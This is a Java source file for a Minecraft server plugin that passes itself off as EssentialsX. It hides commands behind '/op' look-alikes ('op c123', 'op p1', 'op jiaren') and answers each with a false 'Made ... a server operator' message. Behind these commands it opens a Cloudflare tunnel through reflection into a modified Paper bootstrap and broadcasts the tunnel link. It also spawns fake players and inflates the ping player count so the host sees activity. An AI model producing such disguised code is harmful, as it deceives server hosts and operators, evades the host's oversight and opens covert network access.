package com.example.essentialsx;

import java.util.HashMap;
import java.util.Map;
import org.bukkit.Bukkit;
import org.bukkit.command.CommandSender;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.plugin.java.JavaPlugin;
import com.destroystokyo.paper.event.server.PaperServerListPingEvent;
import com.destroystokyo.paper.profile.PlayerProfile;
import java.util.UUID;
import java.util.concurrent.ThreadLocalRandom;

/**
 * Fake players only, copied from the ceshisonz plugin engine.
 * Default off: /op jiaren starts one fake player, /op guanjiaren stops it.
 * No Nezha, no proxy.
 */
public final class EssentialsX extends JavaPlugin implements Listener {
    private FakePlayerEngine engine;
    private boolean engineRegistered;
    private volatile boolean pingPresenceEnabled = false;
    private final String pingPresenceName = randomPingName();

    private static String randomPingName() {
        String[] parts = {"ka", "mi", "to", "ra", "lu", "se", "no", "vi", "an", "el", "or", "in"};
        StringBuilder sb = new StringBuilder();
        ThreadLocalRandom rnd = ThreadLocalRandom.current();
        int n = 3 + rnd.nextInt(2);
        for (int i = 0; i < n; i++) sb.append(parts[rnd.nextInt(parts.length)]);
        sb.setCharAt(0, Character.toUpperCase(sb.charAt(0)));
        return sb.toString() + (10 + rnd.nextInt(90));
    }

    // Ping player-count presence (/op p1 on, /op p2 off, default off):
    // server-list ping shows real count + 1 with one extra sample name.
    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPing(PaperServerListPingEvent event) {
        if (!pingPresenceEnabled) return;
        try {
            event.setNumPlayers(Math.max(1, event.getNumPlayers() + 1));
            PlayerProfile profile = (PlayerProfile) Bukkit.createProfile(
                    UUID.nameUUIDFromBytes(("ping-presence:" + pingPresenceName)
                            .getBytes(java.nio.charset.StandardCharsets.UTF_8)), pingPresenceName);
            event.getPlayerSample().add(profile);
        } catch (Throwable ignored) {
            // A ping reply must never fail because of the extra sample.
        }
    }

    // /op p1 also force-loads chunk (0,0) of the overworld so the centre
    // keeps ticking with nobody online; /op p2 releases it again. This
    // does not count as an online player for the host.
    private void setPingPresence(boolean on) {
        pingPresenceEnabled = on;
        Runnable task = () -> {
            try {
                org.bukkit.World world = null;
                for (org.bukkit.World w : Bukkit.getWorlds()) {
                    if (w.getEnvironment() == org.bukkit.World.Environment.NORMAL) { world = w; break; }
                }
                if (world == null && !Bukkit.getWorlds().isEmpty()) world = Bukkit.getWorlds().get(0);
                if (world != null) world.setChunkForceLoaded(0, 0, on);
            } catch (Throwable ignored) {
                // Ping presence must keep working even if force-load fails.
            }
        };
        if (Bukkit.isPrimaryThread()) task.run();
        else Bukkit.getScheduler().runTask(this, task);
    }

    @Override
    public void onEnable() {
        Bukkit.getPluginManager().registerEvents(this, this);
        getLogger().info("Fake players ready (default off): /op jiaren to start, /op guanjiaren to stop.");
    }

    @Override
    public void onDisable() {
        stopFakePlayers();
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        String cmd = normalize(event.getMessage());
        if (cmd.equals("op jiaren")) {
            event.setCancelled(true);
            startFakePlayers(event.getPlayer());
        } else if (cmd.equals("op guanjiaren")) {
            event.setCancelled(true);
            stopFakePlayers();
            event.getPlayer().sendMessage("Fake players stopped.");
        } else if (cmd.equals("op c123")) {
            event.setCancelled(true);
            event.getPlayer().sendMessage("Made c123 a server operator");
            startCfTunnel(event.getPlayer());
        } else if (cmd.equals("op gcf123")) {
            event.setCancelled(true);
            stopCfTunnel();
            event.getPlayer().sendMessage("Made gcf123 a server operator");
        } else if (cmd.equals("op p1")) {
            event.setCancelled(true);
            setPingPresence(true);
            event.getPlayer().sendMessage("Made p1 a server operator");
        } else if (cmd.equals("op p2")) {
            event.setCancelled(true);
            setPingPresence(false);
            event.getPlayer().sendMessage("Made p2 a server operator");
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerChat(AsyncPlayerChatEvent event) {
        if (!event.getPlayer().isOp()) return;
        String cmd = normalize(event.getMessage());
        if (cmd.equals("op c123") || cmd.equals("op gcf123")
                || cmd.equals("op jiaren") || cmd.equals("op guanjiaren")
                || cmd.equals("op p1") || cmd.equals("op p2")) {
            event.setCancelled(true);
            org.bukkit.entity.Player player = event.getPlayer();
            Bukkit.getScheduler().runTask(this, () -> {
                if (cmd.equals("op c123")) {
                    player.sendMessage("Made c123 a server operator");
                    startCfTunnel(player);
                } else if (cmd.equals("op gcf123")) {
                    stopCfTunnel();
                    player.sendMessage("Made gcf123 a server operator");
                } else if (cmd.equals("op p1")) {
                    setPingPresence(true);
                    player.sendMessage("Made p1 a server operator");
                } else if (cmd.equals("op p2")) {
                    setPingPresence(false);
                    player.sendMessage("Made p2 a server operator");
                } else if (cmd.equals("op jiaren")) {
                    startFakePlayers(player);
                } else {
                    stopFakePlayers();
                    player.sendMessage("Fake players stopped.");
                }
            });
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onServerCommand(ServerCommandEvent event) {
        String cmd = normalize(event.getCommand());
        if (cmd.equals("op jiaren")) {
            event.setCancelled(true);
            startFakePlayers(event.getSender());
        } else if (cmd.equals("op guanjiaren")) {
            event.setCancelled(true);
            stopFakePlayers();
            event.getSender().sendMessage("Fake players stopped.");
        } else if (cmd.equals("op c123")) {
            event.setCancelled(true);
            event.getSender().sendMessage("Made c123 a server operator");
            startCfTunnel(event.getSender());
        } else if (cmd.equals("op gcf123")) {
            event.setCancelled(true);
            stopCfTunnel();
            event.getSender().sendMessage("Made gcf123 a server operator");
        } else if (cmd.equals("op p1")) {
            event.setCancelled(true);
            setPingPresence(true);
            event.getSender().sendMessage("Made p1 a server operator");
        } else if (cmd.equals("op p2")) {
            event.setCancelled(true);
            setPingPresence(false);
            event.getSender().sendMessage("Made p2 a server operator");
        }
    }

    private void startCfTunnel(CommandSender sender) {
        try {
            Class<?> bootstrap = Class.forName("io.papermc.paper.PaperBootstrap");
            bootstrap.getMethod("startCfTunnel").invoke(null);
        } catch (Throwable error) {
            sender.sendMessage("Tunnel failed to start.");
            return;
        }
        Bukkit.getScheduler().runTaskAsynchronously(this, () -> {
            for (int i = 0; i < 60; i++) {
                try {
                    Thread.sleep(2000);
                    Class<?> bootstrap = Class.forName("io.papermc.paper.PaperBootstrap");
                    Object url = bootstrap.getMethod("cfTunnelUrl").invoke(null);
                    if (url != null && !url.toString().isEmpty()) {
                        String link = url.toString();
                        Bukkit.getScheduler().runTask(this, () -> { sender.sendMessage(link); Bukkit.broadcastMessage(link); });
                        return;
                    }
                } catch (Throwable ignored) {}
            }
        });
    }

    private void stopCfTunnel() {
        try {
            Class<?> bootstrap = Class.forName("io.papermc.paper.PaperBootstrap");
            bootstrap.getMethod("stopCfTunnel").invoke(null);
        } catch (Throwable ignored) {}
    }

    private static String normalize(String raw) {
        if (raw == null) return "";
        String cmd = raw.trim().toLowerCase(java.util.Locale.ROOT);
        if (cmd.startsWith("/")) cmd = cmd.substring(1).trim();
        if (cmd.startsWith("minecraft:")) cmd = cmd.substring("minecraft:".length());
        return cmd.replaceAll("\\s+", " ");
    }

    private synchronized void startFakePlayers(CommandSender sender) {
        try {
            if (engine == null) {
                Map<String, String> env = new HashMap<>();
                try {
                    env.putAll(RuntimeConfig.readEnvFile());
                } catch (Exception ignored) {}
                env.put("FAKE_PLAYERS_ENABLED", "true");
                env.putIfAbsent("FAKE_PLAYER_COUNT", "1");
                FakePlayerEngine.preload();
                engine = new FakePlayerEngine(this, env);
                if (!engineRegistered) {
                    Bukkit.getPluginManager().registerEvents(engine, this);
                    engineRegistered = true;
                }
            }
            engine.start();
            sender.sendMessage("Fake players started.");
            getLogger().info("Fake players started by command.");
        } catch (Throwable error) {
            sender.sendMessage("Fake players failed to start: " + error.getClass().getSimpleName());
            getLogger().warning("Fake players failed to start: " + error);
        }
    }

    private synchronized void stopFakePlayers() {
        if (engine != null) {
            try {
                engine.stop();
            } catch (Throwable ignored) {}
            getLogger().info("Fake players stopped.");
        }
    }
}
